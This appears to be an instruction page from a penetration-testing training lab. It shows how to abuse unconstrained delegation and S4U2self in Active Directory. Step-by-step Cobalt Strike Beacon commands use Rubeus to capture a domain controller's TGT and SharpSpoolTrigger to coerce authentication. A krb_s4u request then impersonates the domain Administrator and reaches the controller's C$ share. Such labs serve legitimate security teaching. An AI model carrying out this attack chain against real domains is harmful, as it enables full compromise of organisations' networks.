!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective for this lab is to demonstrate how to abuse S4U2self with the TGT for a computer account.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

<br />

> [!NOTE]
> @lab.Activity(beacon)

===

## Enumeration

1. [ ] Launch Cobalt Strike and connect to the team server.
1. [ ] Use LDAP to find computers configured with unconstrained delegation.
2. [ ] Impersonate the *rsteel* user.
3. [ ] Move laterally to the target machine.

	> [!HELP] You should know how to carry out these steps from previous labs.

===

## Exploitation

1. [] Run Rubeus in monitor mode.
  
    ```Beacon-nocolor
    execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe monitor /interval:3 /targetuser:lon-dc-1$ /nowrap
    ```

1. [] Use a remote authentication trigger to force *lon-dc-1* to authenticate to *lon-ws-1*.
  
    ```Beacon-nocolor
    execute-assembly C:\Tools\SharpSystemTriggers\SharpSpoolTrigger\bin\Release\SharpSpoolTrigger.exe lon-dc-1 lon-ws-1
    ```

    > [!HINT] Rubeus should capture the TGT of lon-dc-1 when it authenticates.

1. [ ] Use the TGT to request a usable service ticket for *cifs/lon-dc-1*, impersonating the default domain administrator.
  
    ```Beacon-nocolor
    krb_s4u /ticket:[TGT] /self /altservice:cifs/lon-dc-1 /impersonateuser:Administrator
    ```

1. [ ] Use the ticket to list the C$ share on *lon-dc-1*.

<br />

> [!KNOWLEDGE] In this lab, you have learned how to combine unconstrained delegation, remote authentication triggers, and s4u2self to compromise any machine in a domain.